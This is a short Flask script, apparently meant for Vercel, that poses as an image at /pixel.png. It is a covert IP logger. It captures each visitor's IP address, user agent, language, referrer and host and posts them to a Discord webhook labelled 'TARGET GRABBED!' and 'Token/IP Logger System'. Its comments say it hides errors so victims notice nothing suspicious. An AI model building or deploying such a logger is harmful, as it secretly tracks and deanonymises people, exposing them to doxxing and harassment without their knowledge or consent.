from flask import Flask, request, send_file
import requests
from datetime import datetime

app = Flask(__name__)

# --- CONFIGURATION ---
# Replace with your actual Discord Webhook URL
WEBHOOK_URL = "YOUR_DISCORD_WEBHOOK_URL_HERE" 
# The exact path to the image you uploaded to your /static/ folder
IMAGE_PATH = "static/success.png" 
# ---------------------

@app.route('/pixel.png')
def logger():
    # 1. GRAB DATA
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    user_agent = request.headers.get('User-Agent', 'Unknown')
    language = request.headers.get('Accept-Language', 'Unknown')
    referrer = request.headers.get('Referer', 'Direct/None')
    host = request.headers.get('Host', 'Unknown')
    timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')

    # 2. FORMAT DISCORD EMBED
    payload = {
        "embeds": [
            {
                "title": "🎯 TARGET GRABBED!",
                "color": 16711680, # Red
                "fields": [
                    {"name": "🌐 IP Address", "value": f"`{ip}`", "inline": False},
                    {"name": "💻 User Agent", "value": f"```{user_agent}```", "inline": False},
                    {"name": "🌍 Language", "value": f"`{language}`", "inline": True},
                    {"name": "🔗 Referrer", "value": f"`{referrer}`", "inline": True},
                    {"name": "📡 Host", "value": f"`{host}`", "inline": True},
                    {"name": "⏰ Timestamp", "value": f"`{timestamp}`", "inline": False},
                ],
                "footer": {"text": "Discord Token/IP Logger System"}
            }
        ]
    }

    # 3. SEND TO WEBHOOK (Silent fail so the user doesn't see an error)
    try:
        requests.post(WEBHOOK_URL, json=payload)
    except Exception as e:
        print(f"Webhook error: {e}")

    # 4. SERVE THE IMAGE (The "Kill")
    try:
        # This sends the actual image file from your /static/ folder
        return send_file(IMAGE_PATH, mimetype='image/png')
    except Exception:
        # Fallback: If the image is missing, serve a transparent 1x1 pixel 
        # so the user sees nothing suspicious and doesn't get a 404 error.
        return " ", 200, {'Content-Type': 'image/png'}

# Vercel needs the app object
# If using Vercel's Python Runtime, it looks for 'app'
